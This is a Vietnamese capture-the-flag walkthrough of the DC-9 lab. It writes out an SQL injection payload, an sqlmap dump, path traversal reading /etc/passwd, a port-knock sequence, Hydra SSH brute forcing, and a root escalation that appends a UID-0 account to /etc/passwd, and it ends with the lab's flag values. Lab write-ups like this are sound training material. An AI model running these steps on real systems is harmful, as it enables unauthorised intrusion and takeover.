# DC-9

![](images/dc-9.png)

![](images/lab_description.png)

**Target:** Lab này yêu cầu chúng ta khai thác **`SQL Injection`** để lấy thông tin quan trọng, rồi brute-force để tìm `username` và `password` login vào bằng **SSH**. Sau đó leo thang đặc quyền bằng **Python script** chạy dưới quyền `sudo`.

## 1. Recon & Vulnerability Assessment

### Quét cổng bằng Nmap

Đầu tiên, mình dùng Nmap để xem máy mục tiêu có những cổng và dịch vụ nào. Cú pháp dưới đây minh họa cách kiểm tra lại hai cổng đáng chú ý trong kết quả quét.

```bash
nmap -sS -p- -T4 -n "$TARGET_IP"
```

| Cổng | Trạng thái ban đầu | Quan sát |
| --- | --- | --- |
| `22/tcp` | `filtered` | Nmap chưa xác định được cổng có mở hay không vì phản hồi bị lọc. |
| `80/tcp` | `open` | Máy chủ web Apache phản hồi. |

> Vì cổng `80` mở, mình bắt đầu từ ứng dụng web. Mình ghi lại trạng thái `filtered` của cổng `22` để đối chiếu nếu tìm được thêm manh mối về SSH.

![](images/nmap.png)

### Khảo sát ứng dụng Staff Detail

Mình mở ứng dụng **Staff Detail** trên trình duyệt và kiểm tra ba chức năng chính.

- **Display All Record** hiển thị toàn bộ **17 bản ghi nhân viên**. Mình dùng con số này để đối chiếu với kết quả tìm kiếm ở bước sau.
- **Search** cho phép tìm nhân viên theo ID. Khi nhập một ID hợp lệ, trang trả về đúng bản ghi tương ứng.
- **Manage** yêu cầu username và password trước khi vào phần quản trị.

![](images/display_all_users.png)

![](images/search_success.png)

![](images/manage.png)

### Xác nhận SQL injection ở chức năng Search

Sau khi biết một truy vấn bình thường chỉ trả về bản ghi khớp ID, mình thử thay đổi đầu vào để xem ứng dụng xử lý điều kiện tìm kiếm như thế nào.

```bash
payload = ' OR 1=1 --
```

![](images/sql_injection.png)

> Lần này, Search trả về đủ **17 bản ghi**, bằng số bản ghi mình thấy ở **Display All Record**.

Sự khác biệt giữa hai lần thử khiến mình nghi dữ liệu từ ô Search được đưa vào câu truy vấn SQL theo cách có thể làm thay đổi điều kiện lọc. Mình thử kiểm tra tương tự ở form đăng nhập của **Manage**, nhưng lần thử đó không giúp mình đăng nhập. Vì đã thấy hành vi bất thường rõ ràng ở **Search**, mình quay lại chức năng này và dùng SQLMap để xác nhận.

```bash
sqlmap -r request.txt -p search --dbs -batch
```

File `request.txt` mình dùng **BurpSuite** để lấy phần `POST /results.php` :

```bash
POST /results.php HTTP/1.1
Host: 192.168.199.209
Content-Length: 24
Cache-Control: max-age=0
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Origin: http://192.168.199.209
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.199.209/search.php
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

search=test

```

![](images/sql_map.png)

### Kiểm tra dữ liệu trong các bảng

Trong dữ liệu mình trích xuất, hai bảng đáng chú ý là `Staff` và `users`.

| Bảng | Dữ liệu mình ghi nhận |
| --- | --- |
| `Staff` | Có dữ liệu tài khoản quản trị web. SQLMap khôi phục được mật khẩu admin từ hash. |
| `users` | Có thông tin đăng nhập của các tài khoản khác. |

![](images/admin_crack.png)

![](images/users_crack.png)

> Mình lưu riêng danh sách tên tài khoản vào `users.txt` và danh sách mật khẩu vào `passwords.txt`. 

## 2. Initial Access

### Từ trang Manage đến phát hiện đọc tệp

Mình dùng tài khoản admin vừa tìm được để đăng nhập. Ngay sau khi đăng nhập, mình thấy thông báo **`File does not exist`**. Nội dung thông báo khiến mình nghĩ ứng dụng đang cố nạp một tệp. Mình vào **Manage** để kiểm tra giả thuyết đó ở phần giao diện dành cho admin.

![](images/file_not_found.png)

```bash
payload = /manage.php?file=../../../../etc/passwd
```

![](images/path_traversal.png)

> Mình xác nhận trang có thể trả về nội dung của một tệp hệ thống nằm ngoài thư mục web. Đây là lỗi **Path Traversal** dẫn đến đọc tệp cục bộ.

### Đối chiếu trạng thái SSH trước và sau port knocking

Mình quay lại manh mối từ lần quét đầu. Cổng `22` ở trạng thái `filtered`, nên mình kiểm tra cấu hình `knockd` để xem SSH có được bảo vệ bằng **port knocking** hay không.

![](images/knockd.png)

Cấu hình cho thấy một chuỗi gồm ba cổng. Sau khi thực hiện chuỗi đó, mình quét lại riêng cổng `22` để kiểm tra trạng thái.

```bash
knock -v -d 500 <IP> 7469 8475 9842 && nmap -p 22 <IP>
```

> Cổng `22/tcp` chuyển từ **`filtered`** sang **`open`**, và SSH đã phản hồi.

![](images/ssh+open.png)

### Kiểm tra các tài khoản SSH

Mình dùng Hydra để kiểm tra các cặp tên tài khoản và mật khẩu thu được từ ứng dụng. 

```bash
hydra -L users.txt -P passwords.txt ssh://<IP> -s 22
```

![](images/hydra_scan_1.png)

> Kết quả cho thấy ba tài khoản có thể đăng nhập qua SSH : `chandlerb`, `joeyt`, `janitor`

Mình đăng nhập và kiểm tra từng tài khoản theo đúng thứ tự đó. Trong mỗi phiên, mình dùng `ls -la` để xem thư mục home, bao gồm các mục ẩn.

```bash
ls -la
```

Khi tới `janitor`, mình thấy một thư mục ẩn chứa thêm một số mật khẩu. Mình bổ sung chúng vào `passwords.txt`, rồi kiểm tra lại với danh sách tên tài khoản ban đầu.

![](images/secret_dir.png)

![](images/hydra_scan_2.png)

> Mình có được thông tin đăng nhập của **`fredf`**.

## 3. Privilege Escalation

### Kiểm tra quyền sudo của `fredf`

Sau khi vào được `fredf`, mình kiểm tra những chương trình tài khoản này được phép chạy qua `sudo`.

```bash
sudo -l
```

![](images/sudo_list.png)

> Kết quả cho thấy `fredf` được phép chạy chương trình **`/opt/devstuff/dist/test/test`** dưới quyền **`root`**.

Khi gọi chương trình để xem cách dùng, mình nhận được dòng sau.

![](images/usage.png)

> Hai từ `read` và `append` gợi ý chương trình nhận một tệp nguồn để đọc và một tệp đích để nối dữ liệu. 

### Xác nhận chương trình nối thêm nội dung

Mình chuẩn bị `a.txt` và `b.txt` với nội dung khác nhau để có thể phân biệt phần dữ liệu gốc với phần được ghi thêm. Trước khi chạy chương trình, mình xem nội dung từng tệp.

```bash
cat a.txt
cat b.txt
```

![](images/a_b_ex.png)

Mình chạy thử với `a.txt` ở vị trí nguồn và `b.txt` ở vị trí đích. Sau đó, mình đọc lại riêng `b.txt`.

```bash
cat b.txt
```

![](images/check_script.png)

> `b.txt` vẫn giữ nội dung ban đầu và có thêm nội dung từ `a.txt` ở cuối.

→ Phép thử xác nhận chương trình thực hiện **append**. Kết hợp với kết quả `sudo -l`, điều này có nghĩa là `fredf` có thể yêu cầu chương trình nối nội dung do mình kiểm soát vào một tệp đích bằng quyền của `root`.

### Xác nhận tác động lên tài khoản hệ thống

Trong lab, mình dùng khả năng ghi thêm với quyền cao để tạo bản ghi cho tài khoản `kailou` có **UID `0`**. 

```bash
openssl passwd -6 -salt kailou 123456
echo 'kailou:<hash>:0:0::/root:/bin/bash' > /tmp/kailou
sudo /opt/devstuff/dist/test/test /tmp/kailou /etc/passwd
id kailou
```

> Kết quả xác nhận `kailou` đã được hệ thống nhận diện với **UID `0`**.

![](images/priv_esc.png)

## 4. Result

Sau khi chuyển tài khoản, mình chạy `id` ngay trong phiên shell mới. Lệnh `id kailou` ở bước trước xác nhận thông tin của tài khoản. Lệnh `id` ở bước này xác nhận quyền của chính phiên shell mình đang dùng.

```bash
id
```

> Kết quả xác nhận phiên shell đang chạy với **UID `0`**.

Mình dùng `find` để xác định vị trí hai file flag, rồi đọc nội dung ở các đường dẫn tìm được.

```bash
cat /home/fredf/local.txt
cat /root/proof.txt
```

![](images/flag.png)

## 🚩 Flags

- `local.txt` — **2485a3ab6ce585819119f1ebf8f4ae9a**
- `proof.txt` — **c48c228d20e1ef1c5a27eba36e1b7223**